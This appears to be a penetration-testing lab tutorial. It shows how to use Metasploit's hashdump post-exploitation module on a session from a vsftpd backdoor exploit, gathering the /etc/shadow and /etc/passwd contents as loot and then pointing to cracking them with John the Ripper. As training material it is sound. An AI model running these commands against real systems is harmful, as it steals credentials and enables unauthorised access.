# Steal unix hashes

## Pre requisites
[Vsftpd Backdoor](vsftpd-backdoor)

## Intro
Using the shell we established in the previous module we will run a post
exploitation module. Unix stores passwords for all users in the /etc/shadow file
This module accepts a session and uses it to grab the hashes and store them in
Metasploits 'loot' which we can later access. Hashes themselves are not useful,
but if we can crack them we will be able to authenticate as any user.

## Activity

    use post/linux/gather/hashdump
    info
    options
    set SESSION 1
    exploit
    loot

You should have some loot with descriptions:
- Linux Unshadowed Password File
- Linux Passwd File
- Linux Password Shadow File

## Extensions

[Crack weak unix passwords with john the ripper](crack-unix-john)
